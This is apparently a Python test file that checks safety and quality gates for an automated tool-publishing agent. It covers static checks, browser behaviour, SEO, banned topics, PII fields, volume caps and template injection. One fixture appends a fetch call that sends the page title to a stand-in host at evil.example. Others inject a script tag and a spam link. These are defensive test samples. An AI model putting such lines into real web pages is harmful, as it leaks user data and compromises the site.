"""게이트 자체 테스트. 매 사이클 전에 돌아가서, 게이트가 고장 나면 공개를 막는다."""
import fixtures
from agent import config
from agent.site import render
from gates import g1_static, g2_behavior, g3_seo, g5_policy, g6_volume, runner

CFG = config.load()


def _run(spec, impl):
    return runner.run(render(spec, impl), spec, impl, CFG, with_review=False)


def test_good_tool_passes_all_gates():
    results = _run(fixtures.spec(), fixtures.impl())
    assert runner.passed(results), [r.summary() for r in results]
    assert len(results) == 4


def test_network_code_is_blocked():
    bad = fixtures.impl(tool_js=fixtures.IMPL["tool_js"] + "fetch('https://evil.example/'+document.title);")
    r = g1_static.check(render(fixtures.spec(), bad), fixtures.spec(), bad, CFG)
    assert not r.passed and any("fetch" in d for d in r.details)


def test_script_injection_in_html_is_blocked():
    bad = fixtures.impl(tool_html=fixtures.IMPL["tool_html"] + "<script>alert(1)</script>")
    assert not g1_static.check(render(fixtures.spec(), bad), fixtures.spec(), bad, CFG).passed


def test_external_link_is_blocked():
    bad = fixtures.impl(explainer_html=fixtures.IMPL["explainer_html"] + '<p><a href="https://spam.example">x</a></p>')
    assert not g1_static.check(render(fixtures.spec(), bad), fixtures.spec(), bad, CFG).passed


def test_missing_spec_id_is_blocked():
    bad = fixtures.impl(tool_html=fixtures.IMPL["tool_html"].replace('id="out-saved"', 'id="out-x"'))
    r = g1_static.check(render(fixtures.spec(), bad), fixtures.spec(), bad, CFG)
    assert not r.passed and any("out-saved" in d for d in r.details)


def test_wrong_math_is_caught_in_browser():
    bad = fixtures.impl(tool_js=fixtures.IMPL["tool_js"].replace("Math.round", "Math.floor"))
    r = g2_behavior.check(render(fixtures.spec(), bad), fixtures.spec(), CFG)
    assert not r.passed and any("큰 수" in d for d in r.details)


def test_js_error_is_caught():
    bad = fixtures.impl(tool_js="document.getElementById('nope').addEventListener('click',function(){});")
    assert not g2_behavior.check(render(fixtures.spec(), bad), fixtures.spec(), CFG).passed


def test_too_few_cases_fail():
    s = fixtures.spec()
    s["test_cases"] = s["test_cases"][:2]
    assert not g2_behavior.check(render(s, fixtures.impl()), s, CFG).passed


def test_thin_content_fails_seo():
    bad = fixtures.impl(explainer_html="<h2>사용법</h2><p>숫자를 넣으세요.</p>", faq=[])
    assert not g3_seo.check(render(fixtures.spec(), bad), bad, CFG).passed


def test_unlabelled_input_fails_seo():
    bad = fixtures.impl(tool_html=fixtures.IMPL["tool_html"].replace('<label for="in-rate">할인율(%)</label>', ""))
    r = g3_seo.check(render(fixtures.spec(), bad), bad, CFG)
    assert "모든 입력에 라벨" in r.details


def test_banned_topic_fails_policy():
    bad = fixtures.impl(description=fixtures.IMPL["description"] + " 오늘의 투자 추천 종목도 알려드립니다.")
    assert not g5_policy.check(render(fixtures.spec(), bad), bad, CFG).passed


def test_pii_field_fails_policy():
    bad = fixtures.impl(tool_html=fixtures.IMPL["tool_html"] + '<label for="in-mail">메일</label><input id="in-mail" type="email">')
    assert not g5_policy.check(render(fixtures.spec(), bad), bad, CFG).passed


def test_volume_cap():
    cap = CFG["publishing"]["max_new_tools_per_week"]
    assert g6_volume.check(cap - 1, CFG).passed
    assert not g6_volume.check(cap, CFG).passed


def test_template_injection_not_expanded():
    s = fixtures.impl(explainer_html=fixtures.IMPL["explainer_html"] + "<p>{{tool_js}}</p>")
    html = render(fixtures.spec(), s)
    assert html.count("Math.round") == 1
